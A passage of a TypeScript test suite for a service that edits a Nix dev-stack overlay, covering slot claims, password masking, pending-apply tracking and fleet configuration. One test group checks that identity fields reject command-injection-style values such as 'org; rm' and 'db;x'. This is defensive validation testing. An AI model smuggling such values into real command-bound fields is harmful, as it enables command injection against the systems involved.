    overlay: OverlayStoreService;
    path: string;
    registry: StackRegistryClient;
  }> {
    process.env.DEVENV_ROOT = mkdtempSync(join(tmpdir(), 'lab-overlay-'));
    createdDirs.push(process.env.DEVENV_ROOT);
    const path = join(process.env.DEVENV_ROOT, 'stack.local.nix');
    writeFileSync(
      path,
      '{ ... }:\n{\n  ports.postgres = 5433;\n  fleet.zones."sim-zone".nodes."gpu-1" = { "index" = 0; };\n}\n',
    );
    seedEval.stdout = evalSeedJson({
      'stack.slot': opts.slot ?? 0,
      ports: { ...EVAL_SEED.ports, postgres: 5433 },
      fleet: OWNED_FLEET,
    });
    const registry = opts.registry ?? emptyRegistry();
    const overlay = new OverlayStoreService(
      new RenderedConfigService(new ProcessComposeClient()),
      NULL_OP_LEASE_GATE,
      registry,
    );
    await overlay.reseed();
    return { overlay, path, registry };
  }

  it('renders a changed slot as a plain line, drops fleet/port pins, and leaves a reslot pending', async () => {
    const { overlay, path } = await setupOwned();

    await overlay.setStackSlot(2);

    const text = readFileSync(path, 'utf8');
    expect(text).toContain('stack.slot = 2;');
    expect(text).not.toContain('ports.postgres');
    expect(text).not.toContain('fleet.zones');
    expect(overlay.slot()).toBe(2);
    expect(overlay.pendingClasses()).toContain('reslot');
    expect(overlay.fleetCustomized()).toBe(false);
  });

  it('rejects a slot owned by a live sibling and writes nothing', async () => {
    const registryDir = mkdtempSync(join(tmpdir(), 'stack-registry-'));
    createdDirs.push(registryDir);
    const sibling = mkdtempSync(join(tmpdir(), 'lab-sibling-'));
    createdDirs.push(sibling);
    writeFileSync(
      join(registryDir, 'stack-2.json'),
      JSON.stringify({ slot: 2, checkout: sibling, pcDaemonPid: 0, state: 'up' }),
    );
    const { overlay, path } = await setupOwned({ registry: new StackRegistryClient(registryDir) });
    const before = readFileSync(path);

    await expect(overlay.setStackSlot(2)).rejects.toThrow(ConflictException);
    await expect(overlay.setStackSlot(2)).rejects.toThrow(`slot 2 already claimed by ${sibling}`);
    expect(readFileSync(path).equals(before)).toBe(true);
    expect(overlay.slot()).toBe(0);
  });

  it('allows a slot whose registry entry is stale', async () => {
    const registryDir = mkdtempSync(join(tmpdir(), 'stack-registry-'));
    createdDirs.push(registryDir);
    writeFileSync(
      join(registryDir, 'stack-3.json'),
      JSON.stringify({ slot: 3, checkout: join(registryDir, 'deleted-checkout'), pcDaemonPid: 0, state: 'up' }),
    );
    const { overlay, path } = await setupOwned({ registry: new StackRegistryClient(registryDir) });

    await overlay.setStackSlot(3);

    expect(readFileSync(path, 'utf8')).toContain('stack.slot = 3;');
  });

  it('routes a changed slot from a config save through the rebase path', async () => {
    const { overlay, path } = await setupOwned();

    const res = await overlay.setStackConfig({ entries: {}, slot: 4 });

    expect(res.applied).toContain('stack.slot');
    expect(readFileSync(path, 'utf8')).toContain('stack.slot = 4;');
    expect(overlay.pendingClasses()).toContain('reslot');
  });

  it('refuses a save that moves the slot and carries entries, and writes nothing', async () => {
    const { overlay, path } = await setupOwned();
    const before = readFileSync(path);

    await expect(overlay.setStackConfig({ entries: { 'ports.postgres': '5433' }, slot: 2 })).rejects.toThrow(
      ConflictException,
    );

    expect(readFileSync(path).equals(before)).toBe(true);
    expect(overlay.slot()).toBe(0);
  });

  it('writes no stack.slot line for a save that leaves the slot unchanged', async () => {
    const { overlay, path } = await setupOwned();

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    expect(readFileSync(path, 'utf8')).not.toContain('stack.slot');
  });

  it('arms no reslot for a slot pinned before any snapshot existed', async () => {
    process.env.DEVENV_ROOT = mkdtempSync(join(tmpdir(), 'lab-overlay-'));
    createdDirs.push(process.env.DEVENV_ROOT);
    writeFileSync(join(process.env.DEVENV_ROOT, 'stack.local.nix'), '{ ... }:\n{\n  stack.slot = 3;\n}\n');
    seedEval.stdout = evalSeedJson({ 'stack.slot': 3 });
    const overlay = new OverlayStoreService(
      new RenderedConfigService(new ProcessComposeClient()),
      NULL_OP_LEASE_GATE,
      emptyRegistry(),
    );

    await overlay.reseed();

    expect(overlay.overlayEntries()['stack.slot']).toBe('3');
    expect(overlay.pendingClasses()).not.toContain('reslot');
  });

  it('reads the slot the host registry holds for this checkout', async () => {
    const registryDir = mkdtempSync(join(tmpdir(), 'stack-registry-'));
    createdDirs.push(registryDir);
    const { overlay } = await setupOwned({ registry: new StackRegistryClient(registryDir) });
    writeFileSync(
      join(registryDir, 'stack-6.json'),
      JSON.stringify({ slot: 6, checkout: process.env.DEVENV_ROOT, pcDaemonPid: 0, state: 'up' }),
    );

    expect(overlay.heldSlot()).toBe(6);
  });

  it('surfaces the seeded slot on the config catalog', async () => {
    const { overlay } = await setupOwned({ slot: 5 });

    expect(overlay.slot()).toBe(5);
    expect(overlay.stackConfig().slot).toBe(5);
  });
});

describe('OverlayStoreService — the pg password never reaches the client', () => {
  it('masks the password on the stack config read and keeps every other identity field', async () => {
    const { overlay } = await setupWithRoot();

    const { identity } = overlay.stackConfig();

    expect(identity.pg.password).toBe('***');
    expect(identity.pg.user).toBe('labpg');
    expect(identity.pg.db).toBe('labdb');
    expect(identity.orgId).toBe('org-uuid');
  });

  it('masks the redis and mailpit passwords the network mode turns on', async () => {
    const { overlay } = await setupWithRoot();

    const { identity } = overlay.stackConfig();

    expect(identity.redis.password).toBe('***');
    expect(identity.mailpit.password).toBe('***');
  });

  it('reads a masked datastore secret back as unchanged rather than storing the mask', async () => {
    const { overlay, dir } = await setupWithRoot();

    await overlay.setStackConfig({ entries: { 'identity.redis.password': '***', 'identity.pg.user': 'other' } });

    const written = readFileSync(join(dir, 'stack.local.nix'), 'utf8');
    expect(written).not.toContain('***');
    expect(written).toContain('identity.redis.password = "labredis";');
  });

  it('leaves an unset password empty instead of masking it into a value', () => {
    const { overlay } = setupUnseeded();

    expect(overlay.stackConfig().identity.pg.password).toBe('');
  });
});

describe('OverlayStoreService — a write leaves provenance stale until the tree reads again', () => {
  it('re-evaluates once on the first tree read after a write', async () => {
    const { overlay } = await setupWithRoot();
    overlay.configTree();
    const before = seedEval.calls;

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });
    overlay.configTree();

    expect(seedEval.calls).toBe(before + 1);
  });

  it('does not re-evaluate on a tree read with no write in between', async () => {
    const { overlay } = await setupWithRoot();
    overlay.configTree();
    const before = seedEval.calls;

    overlay.configTree();
    overlay.configTree();

    expect(seedEval.calls).toBe(before);
  });
});

describe('OverlayStoreService.stackPending', () => {
  const idle = { status: 'idle' as const };

  it('reports a clean stack with no strongest class rather than a placeholder one', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);

    const pending = overlay.stackPending(idle);

    expect(pending.savedNotApplied).toEqual({ paths: [], classes: [] });
    expect(pending.strongestClass).toBeNull();
    expect(pending.rebindArmed).toBe(false);
  });

  it('lists what a save moved away from the applied state and names the strongest class among it', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);

    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn', 'ports.postgres': '5433' } });
    const pending = overlay.stackPending(idle);

    expect(pending.savedNotApplied.paths).toEqual(['ports.postgres', 'stackDefaults.hub.LOG_LEVEL']);
    expect(pending.savedNotApplied.classes).toEqual(['reload-hub', 'rebind-recreate']);
    expect(pending.strongestClass).toBe('rebind-recreate');
    expect(pending.rebindArmed).toBe(true);
  });

  it('reports no recreate for a save that only reloads a service', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);

    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });

    expect(overlay.stackPending(idle).rebindArmed).toBe(false);
  });

  it('names a path needing a datastore reset instead of offering an action for it', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);

    await overlay.setStackConfig({ entries: { 'identity.pg.db': 'other' } });

    expect(overlay.stackPending(idle).resetRequired).toEqual(['identity.pg.db']);
  });

  it('clears a row once an apply records its class', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'ports.postgres': '5433' } });

    applyEverything(overlay);

    expect(overlay.stackPending(idle).savedNotApplied).toEqual({ paths: [], classes: [] });
  });

  it('reads every overridden class but the destructive ones as pending until something records it', async () => {
    const { overlay } = await setupWithRoot();

    expect(overlay.stackPending(idle).savedNotApplied.classes).toEqual(['redeploy', 'rebind-recreate']);
  });

  it('treats a corrupt snapshot like a missing one for the destructive classes', async () => {
    const path = snapshotPath()!;
    mkdirSync(dirname(path), { recursive: true });
    writeFileSync(path, '{ not json');

    const { overlay } = await setupWithRoot();

    expect(overlay.pendingClasses()).toEqual(['redeploy', 'rebind-recreate']);
    expect(overlay.stackPending(idle).resetRequired).toEqual([]);
  });

  it('reports nothing pending while the mirror is unseeded rather than a guess', () => {
    const { overlay } = setupUnseeded();

    expect(overlay.stackPending(idle).savedNotApplied).toEqual({ paths: [], classes: [] });
  });

  it('carries the restart marker through, so a failed restart never reads as idle', async () => {
    const { overlay } = await setupWithRoot();

    expect(overlay.stackPending({ status: 'failed', reason: 'boom' }).restart).toEqual({
      status: 'failed',
      reason: 'boom',
    });
  });
});

describe('OverlayStoreService.configTree — secrets', () => {
  it('sends neither value of a secret, only fingerprints of both', async () => {
    const { overlay } = await setupWithRoot();

    const row = overlay.configTree().entries.find((e) => e.path === 'identity.pg.password');

    expect(row?.value).toBe('***');
    expect(row?.default).toBe('***');
    expect(row?.valueDigest).toBeDefined();
    expect(row?.defaultDigest).toBeDefined();
  });

  it('detects an overridden secret from the digests alone', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'identity.pg.password': 'different' } });

    const row = overlay.configTree().entries.find((e) => e.path === 'identity.pg.password');

    expect(row?.overridden).toBe(true);
    expect(row?.valueDigest).not.toBe(row?.defaultDigest);
  });

  it('keeps a declared-but-unset knob null rather than collapsing it to a blank', async () => {
    const { overlay } = await setupWithRoot();

    const row = overlay.configTree().entries.find((e) => e.path === 'stackDefaults.hub.HUB_REPO_PATH');

    expect(row?.default).toBeNull();
  });
});

describe('OverlayStoreService — the retired stackCounts phantom', () => {
  it('writes no stackCounts line, so the next save cleans it out of an existing overlay', async () => {
    const { overlay, dir } = await setupWithRoot();

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).not.toContain('stackCounts');
  });

  it('refuses a write to the retired path instead of persisting a number nothing reads', async () => {
    const { overlay } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'stackCounts.spoke': '4' } });

    expect(res.rejected).toEqual([{ path: 'stackCounts.spoke', reason: 'no-writer' }]);
  });

  it('reports the measured zone and bridge counts in its place', async () => {
    const { overlay } = await setupWithRoot();

    expect(overlay.stackConfig().topology).toEqual({ zones: 0, bridges: 2 });
  });
});

describe('OverlayStoreService — a knob the option declares no value for', () => {
  it('reports null on both surfaces, so neither one invents a blank', async () => {
    // the derived value would fill both sides in, and turbo does not forward this var, so leaving it
    // to the ambient environment made the check unable to fail
    vi.stubEnv('HUB_REPO_PATH', '');
    const { overlay } = await setupWithRoot();
    const path = 'stackDefaults.hub.HUB_REPO_PATH';

    const treeRow = overlay.configTree().entries.find((e) => e.path === path);
    const knob = overlay.stackConfig().knobs.hub.find((k) => k.path === path);

    expect(treeRow?.default).toBeNull();
    expect(knob?.default).toBeNull();
  });

  it('agrees across both surfaces for every knob, whatever the environment holds', async () => {
    const { overlay } = await setupWithRoot();
    const tree = new Map(overlay.configTree().entries.map((e) => [e.path, e.value]));

    for (const group of ['hub', 'spoke'] as const) {
      for (const knob of overlay.stackConfig().knobs[group]) {
        expect(tree.get(knob.path)).toBe(knob.default);
      }
    }
  });
});

describe('OverlayStoreService — pending is the overlay measured against the applied snapshot', () => {
  const idle = { status: 'idle' as const };
  const TWO_ZONES = [
    { name: 'sim-zone', index: 0, bridges: 1 },
    { name: 'edge', index: 1, bridges: 1 },
  ];

  beforeEach(() => {
    seedEval.stdout = evalSeedJson({ fleet: { network: BASE_NETWORK } });
  });

  it('clears a path saved back to the value the last apply recorded', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });
    applyEverything(overlay);
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'info' } });
    expect(overlay.pendingClasses()).toEqual(['reload-hub']);

    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });

    expect(overlay.pendingClasses()).toEqual([]);
  });

  it('names the pending path, not the rest of its class', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({
      entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn', 'stackDefaults.hub.AUTH_BYPASS_ENABLED': 'true' },
    });
    applyEverything(overlay);
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'info' } });

    expect(overlay.pendingClasses()).toEqual(['reload-hub']);
    expect(overlay.pendingPaths()).toEqual(['stackDefaults.hub.LOG_LEVEL']);
  });

  it('clears a path saved back to its default when no apply ever saw the change', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);
    await overlay.setStackConfig({ entries: { 'ports.postgres': '5433' } });

    await overlay.setStackConfig({ entries: { 'ports.postgres': null } });

    expect(overlay.stackPending(idle).savedNotApplied).toEqual({ paths: [], classes: [] });
  });

  it('keeps a revert pending once an apply has read the override it removes', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'ports.postgres': '5433' } });
    applyEverything(overlay);

    await overlay.setStackConfig({ entries: { 'ports.postgres': null } });

    expect(overlay.stackPending(idle).savedNotApplied.paths).toEqual(['ports.postgres']);
    expect(overlay.pendingClasses()).toContain('rebind-recreate');
  });

  it('clears only the class the apply reached', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);
    await overlay.setStackConfig({
      entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn', 'stackDefaults.spoke.LOG_LEVEL': 'error' },
    });

    overlay.recordApplied(APPLY_SATISFIES['reload-hub'], 'run-1');

    expect(overlay.stackPending(idle).savedNotApplied.paths).toEqual(['stackDefaults.spoke.LOG_LEVEL']);
  });

  it('keeps a datastore-reset path pending after a recreate, which does not perform one', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);
    await overlay.setStackConfig({ entries: { 'identity.pg.user': 'other', 'ports.postgres': '5433' } });

    overlay.recordApplied(APPLY_SATISFIES['rebind-recreate'], 'run-1');

    const pending = overlay.stackPending(idle);
    expect(pending.savedNotApplied.paths).toEqual(['identity.pg.user']);
    expect(pending.resetRequired).toEqual(['identity.pg.user']);
  });

  it('records nothing pending for a class no action can apply', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true', 'stackCounts.spoke': '2' } });

    expect(overlay.stackPending(idle).savedNotApplied).toEqual({ paths: [], classes: [] });
  });

  it('keeps the rows across a restart of the control center, since the snapshot is on disk', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });

    seedEval.stdout = evalSeedJson({ stackOverrides: { hub: { LOG_LEVEL: 'warn' } } });
    const restarted = makeOverlay();
    await restarted.reseed();

    expect(restarted.stackPending(idle).savedNotApplied.paths).toEqual(['stackDefaults.hub.LOG_LEVEL']);
    overlay.recordApplied(APPLY_SATISFIES['reload-hub'], 'run-1');
    expect(restarted.pendingClasses()).toEqual([]);
  });

  describe('an option knob the overlay sets, across a restart of the control center', () => {
    const VRRP = 'vrrpSim.enable';
    const restartWithOptionOnDisk = async (): Promise<{ restarted: OverlayStoreService; dir: string }> => {
      const { overlay, dir } = await setupWithRoot();
      applyEverything(overlay);
      await overlay.setStackConfig({ entries: { [VRRP]: 'true' } });
      applyEverything(overlay);
      seedEval.stdout = evalSeedJson({
        fleet: { network: BASE_NETWORK },
        configModel: {
          catalog: KNOB_CATALOG,
          values: KNOB_VALUES.map((v) => (v.path === VRRP ? { path: VRRP, value: true } : v)),
          provenance: [...KNOB_PROVENANCE, { path: VRRP, files: ['stack.local.nix'], perKey: {} }],
        },
      });
      const restarted = makeOverlay();
      await restarted.reseed();
      return { restarted, dir };
    };

    it('reads nothing pending once an apply has read the option', async () => {
      const { restarted } = await restartWithOptionOnDisk();

      expect(restarted.stackPending(idle).savedNotApplied).toEqual({ paths: [], classes: [] });
    });

    it('keeps the option line when the next save touches another knob', async () => {
      const { restarted, dir } = await restartWithOptionOnDisk();

      await restarted.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });

      expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).toContain(`${VRRP} = true;`);
    });

    it('does not adopt an option only another file sets', async () => {
      const { overlay } = await setupWithRoot();
      seedEval.stdout = evalSeedJson({
        fleet: { network: BASE_NETWORK },
        configModel: {
          catalog: KNOB_CATALOG,
          values: KNOB_VALUES.map((v) => (v.path === VRRP ? { path: VRRP, value: true } : v)),
          provenance: [...KNOB_PROVENANCE, { path: VRRP, files: ['devenv.local.nix'], perKey: {} }],
        },
      });
      await overlay.reseed();

      expect(overlay.overlayEntries()[VRRP]).toBeUndefined();
    });
  });

  it('leaves a fleet save to the engine manifest diff instead of a stack row', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);

    overlay.setFleetConfig({ nodes: [{ name: 'gpu-1', spec: { cpus: 8 } }], network: { domain: 'lab.test' } });

    expect(overlay.pendingClasses()).not.toContain('fleet-op');
    expect(overlay.stackPending(idle).savedNotApplied).toEqual({ paths: [], classes: [] });
  });

  it('leaves the network clean after a node-only save over the base network', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);

    overlay.setFleetConfig({ nodes: [{ name: 'gpu-1', spec: {} }] });

    expect(overlay.pendingClasses()).not.toContain('fleet-net');
    expect(overlay.stackPending(idle).savedNotApplied.paths).toEqual([]);
  });

  it('reads a slot move that drops fleet ownership as the slot alone, not a removed network', async () => {
    const registryDir = mkdtempSync(join(tmpdir(), 'stack-registry-'));
    createdDirs.push(registryDir);
    process.env.DEVENV_ROOT = mkdtempSync(join(tmpdir(), 'lab-overlay-'));
    createdDirs.push(process.env.DEVENV_ROOT);
    const overlay = new OverlayStoreService(
      new RenderedConfigService(new ProcessComposeClient()),
      NULL_OP_LEASE_GATE,
      new StackRegistryClient(registryDir),
    );
    await overlay.reseed();
    overlay.setFleetConfig({ nodes: [{ name: 'gpu-1', spec: {} }] });
    applyEverything(overlay);

    await overlay.setStackSlot(2);

    expect(overlay.stackPending(idle).savedNotApplied).toEqual({ paths: ['stack.slot'], classes: ['reslot'] });
  });

  it('keeps an applied network override clean across a reseed, and keeps writing it', async () => {
    const { overlay, dir } = await setupWithRoot();
    overlay.setFleetConfig({ nodes: [{ name: 'gpu-1', spec: {} }], network: { cidr: '192.168.210.0/24' } });
    applyEverything(overlay);

    seedEval.stdout = evalSeedJson({
      fleet: {
        network: { ...BASE_NETWORK, cidr: '192.168.210.0/24' },
        zones: { 'sim-zone': { index: 0, bridges: 1, nodes: { 'gpu-1': { index: 0 } } } },
      },
    });
    await overlay.reseed();

    expect(overlay.stackPending(idle).savedNotApplied).toEqual({ paths: [], classes: [] });
    overlay.setFleetConfig({ nodes: [{ name: 'gpu-1', spec: { cpus: 4 } }] });
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).toContain('fleet.network.cidr = "192.168.210.0/24";');
    expect(overlay.stackPending(idle).savedNotApplied).toEqual({ paths: [], classes: [] });
  });

  it('keeps a network save pending until the fleet apply that read it also restarted the spoke', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);
    overlay.setFleetConfig({ nodes: [{ name: 'gpu-1', spec: {} }], network: { cidr: '192.168.210.0/24' } });

    overlay.recordApplied(APPLY_SATISFIES['fleet-op'], 'run-1');
    expect(overlay.stackPending(idle).savedNotApplied).toEqual({
      paths: ['fleet.network.cidr'],
      classes: ['fleet-net'],
    });

    overlay.recordApplied(APPLY_SATISFIES['fleet-net'], 'run-2');
    expect(overlay.pendingClasses()).toEqual([]);
  });

  it('records a network apply only against the network the apply started from', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);
    overlay.setFleetConfig({ nodes: [{ name: 'gpu-1', spec: {} }], network: { bmc_cidr: '192.168.106.0/24' } });
    const captured = overlay.overlayEntries();

    overlay.setFleetConfig({ nodes: [{ name: 'gpu-1', spec: {} }], network: { bmc_cidr: '192.168.107.0/24' } });
    overlay.recordApplied(APPLY_SATISFIES['fleet-net'], 'run-1', captured);

    expect(overlay.stackPending(idle).savedNotApplied.paths).toEqual(['fleet.network.bmc_cidr']);
  });

  it('reports no unread write while the file is the one this process wrote', async () => {
    const { overlay } = await setupWithRoot();

    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });

    expect(overlay.stackPending(idle).unknownSince).toBeNull();
  });

  it('reports an overlay write it has not read yet, and re-reads it', async () => {
    const { overlay, dir } = await setupWithRoot();
    const overlayFile = join(dir, 'stack.local.nix');
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });
    const before = seedEval.calls;

    writeFileSync(overlayFile, '{ }\n');
    const future = new Date(Math.ceil(Date.now() / 1000) * 1000 + 60_000);
    utimesSync(overlayFile, future, future);

    const recorded = new Date(statSync(overlayFile).mtimeMs).toISOString();
    expect(overlay.stackPending(idle).unknownSince).toBe(recorded);
    await overlay.reseed();
    expect(seedEval.calls).toBeGreaterThan(before);
    expect(overlay.stackPending(idle).unknownSince).toBeNull();
  });

  it('names the zone seed steps while a zone index move is outstanding', async () => {
    const { overlay } = await setupWithRoot();
    overlay.setZonesConfig({ zones: TWO_ZONES, nodeZones: {} });
    applyEverything(overlay);

    overlay.setZonesConfig({ zones: [TWO_ZONES[0], { name: 'edge', index: 2, bridges: 1 }], nodeZones: {} });

    const pending = overlay.stackPending(idle);
    expect(pending.savedNotApplied.classes).toEqual(['zone-seed']);
    expect(pending.zoneSteps.map((step) => step.id)).toEqual([
      'sim:seed',
      'redis-acl:seed',
      'zone-crypto:mint-tokens',
      'restart the bridges',
    ]);
  });

  it('drops the zone steps once the seed op records its class', async () => {
    const { overlay } = await setupWithRoot();
    overlay.setZonesConfig({ zones: TWO_ZONES, nodeZones: {} });
    applyEverything(overlay);
    overlay.setZonesConfig({ zones: [TWO_ZONES[0], { name: 'edge', index: 2, bridges: 1 }], nodeZones: {} });

    overlay.recordApplied(APPLY_SATISFIES['zone-seed'], 'run-1');

    const pending = overlay.stackPending(idle);
    expect(pending.savedNotApplied.paths).toEqual([]);
    expect(pending.zoneSteps).toEqual([]);
  });

  it('offers no zone seed for an added zone, which only a recreate can start bridges for', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);

    overlay.setZonesConfig({ zones: TWO_ZONES, nodeZones: {} });

    const pending = overlay.stackPending(idle);
    expect(pending.savedNotApplied).toEqual({ paths: ['fleet.zones'], classes: ['zone-roster'] });
    expect(pending.zoneSteps).toEqual([]);
  });
});

describe('OverlayStoreService — the overlay carries only what differs from a default', () => {
  it('writes a fleet network line only for a value the base network does not already hold', async () => {
    seedEval.stdout = evalSeedJson({ fleet: { network: BASE_NETWORK } });
    const { overlay, dir } = await setupWithRoot();

    overlay.setFleetConfig({
      nodes: [{ name: 'gpu-1', spec: {} }],
      network: { domain: 'lab.test', cidr: '192.168.210.0/24' },
    });

    const text = readFileSync(join(dir, 'stack.local.nix'), 'utf8');
    expect(text).toContain('fleet.network.cidr = "192.168.210.0/24";');
    expect(text).not.toMatch(/fleet\.network\.(name|domain|bmc_cidr)/);
  });

  it('writes no line for an option saved back to its declared default', async () => {
    const { overlay, dir } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'spoke.watch': 'false' } });
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).toContain('spoke.watch = false;');

    const res = await overlay.setStackConfig({ entries: { 'spoke.watch': 'true' } });

    expect(res.applied).toEqual([]);
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).not.toContain('spoke.watch');
  });
});

describe('OverlayStoreService — identity values the datastores splice into a command', () => {
  it('refuses a postgres user or database outside the identifier charset', async () => {
    const { overlay } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'identity.pg.user': 'a:b', 'identity.pg.db': 'db;x' } });

    expect(res.rejected.map((r) => [r.path, r.reason])).toEqual([
      ['identity.pg.db', 'not-coercible'],
      ['identity.pg.user', 'not-coercible'],
    ]);
  });

  it('refuses an org id that is not a uuid and takes one that is', async () => {
    const { overlay } = await setupWithRoot();

    const bad = await overlay.setStackConfig({ entries: { 'identity.orgId': 'org; rm' } });
    const good = await overlay.setStackConfig({
      entries: { 'identity.orgId': '0b7a9f2e-4c1d-4e8b-9a3f-2d6c5e1b7a90', 'identity.pg.user': 'lab_user' },
    });

    expect(bad.rejected).toEqual([{ path: 'identity.orgId', reason: 'not-coercible', detail: 'uuid' }]);
    expect(good.rejected).toEqual([]);
  });
});

describe('OverlayStoreService.fleetTombstones — a node the overlay alone declares', () => {
  it('lets a node this session added and then dropped be pruned without a fresh eval', async () => {
    const { overlay } = await setupWithRoot();
    overlay.setFleetConfig({ nodes: [{ name: 'fresh-1', spec: { cpus: 2 } }] });

    overlay.setFleetConfig({ nodes: [] });

    expect(overlay.fleetTombstones()).toEqual([{ name: 'fresh-1', zone: 'sim-zone', baseDeclared: false }]);
  });

  it('keeps a node the base declares from being pruned', async () => {
    seedEval.stdout = evalSeedJson({
      fleet: { zones: { 'sim-zone': { index: 0, bridges: 1, nodes: { 'gpu-1': { index: 0 } } } } },
      labFleetNodeFiles: { 'sim-zone': { 'gpu-1': ['devenv/modules/fleet-topology.nix'] } },
    });
    const { overlay } = await setupWithRoot();
    overlay.setFleetConfig({ nodes: [{ name: 'gpu-1', spec: { cpus: 2 } }] });

    overlay.setFleetConfig({ nodes: [] });

    expect(overlay.fleetTombstones()).toEqual([{ name: 'gpu-1', zone: 'sim-zone', baseDeclared: true }]);
  });
});

describe('OverlayStoreService — a masked password submitted back is not a new password', () => {
  it('keeps the stored value when the client echoes the mask', async () => {
    const { overlay, dir } = await setupWithRoot();

    await overlay.setStackConfig({ entries: { 'identity.pg.password': '***' } });

    const text = readFileSync(join(dir, 'stack.local.nix'), 'utf8');
    expect(text).toContain('identity.pg.password = "labpass"');
    expect(text).not.toContain('identity.pg.password = "***"');
  });

  it('stores a genuinely new password', async () => {
    const { overlay, dir } = await setupWithRoot();

    await overlay.setStackConfig({ entries: { 'identity.pg.password': 'fresh' } });

    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).toContain('identity.pg.password = "fresh"');
  });
});

describe('OverlayStoreService — recovering an overlay whose own value broke the eval', () => {
  const POISONED = [
    '{ ... }:',
    '{',
    '  ports.postgres = 5433;',
    '  stack.fleetNodeCount = 9999;',
    '  fleet.zones."sim-zone".nodes."gpu-1" = {',
    '    "index" = 0;',
    '  };',
    '}',
    '',
  ].join('\n');

  async function setupPoisoned(): Promise<{ overlay: OverlayStoreService; path: string }> {
    seedEval.error = new Error('devenv eval failed: value 9999 is out of range');
    const { overlay, dir } = setupUnseeded();
    const path = join(dir, 'stack.local.nix');
    writeFileSync(path, POISONED);
    await overlay.reseed();
    return { overlay, path };
  }

  it('drops the line a removal names even though the mirror never seeded', async () => {
    const { overlay, path } = await setupPoisoned();

    const res = await overlay.setStackConfig({ entries: { 'stack.fleetNodeCount': null } });

    expect(res.applied).toEqual(['stack.fleetNodeCount']);
    expect(readFileSync(path, 'utf8')).not.toContain('fleetNodeCount');
    expect(readFileSync(path, 'utf8')).toContain('ports.postgres = 5433;');
  });

  it('refuses a multi-line block outright rather than orphaning its body', async () => {
    const { overlay, path } = await setupPoisoned();
    const before = readFileSync(path);

    const res = await overlay.setStackConfig({ entries: { 'fleet.zones."sim-zone".nodes."gpu-1"': null } });

    expect(res.applied).toEqual([]);
    expect(res.rejected).toEqual([{ path: 'fleet.zones."sim-zone".nodes."gpu-1"', reason: 'no-overlay-line' }]);
    expect(readFileSync(path).equals(before)).toBe(true);
  });

  it('names a path that has no line instead of reporting it removed', async () => {
    const { overlay, path } = await setupPoisoned();
    const before = readFileSync(path);

    const res = await overlay.setStackConfig({ entries: { 'telemetry.enable': null } });

    expect(res.applied).toEqual([]);
    expect(res.rejected).toEqual([{ path: 'telemetry.enable', reason: 'no-overlay-line' }]);
    expect(readFileSync(path).equals(before)).toBe(true);
  });

  it('still refuses a write that sets a value rather than removing one', async () => {
    const { overlay, path } = await setupPoisoned();
    const before = readFileSync(path);

    await expect(
      overlay.setStackConfig({ entries: { 'stack.fleetNodeCount': null, 'telemetry.enable': 'true' } }),
    ).rejects.toThrow(ServiceUnavailableException);
    expect(readFileSync(path).equals(before)).toBe(true);
  });
});

describe('OverlayStoreService — the overlay file moving underneath', () => {
  it('reseeds after the overlay is removed, so the read stops serving the dropped override', async () => {
    const { overlay, dir } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });
    expect(overlay.stackConfig().values.hub).toEqual({ LOG_LEVEL: 'warn' });

    rmSync(join(dir, 'stack.local.nix'));
    overlay.stackConfig();
    await overlay.reseed();

    expect(overlay.stackConfig().values.hub).toEqual({});
  });

  it('reseeds after a foreign edit bumps the mtime', async () => {
    const { overlay, dir } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });
    const before = seedEval.calls;

    const later = new Date(Date.now() + 60_000);
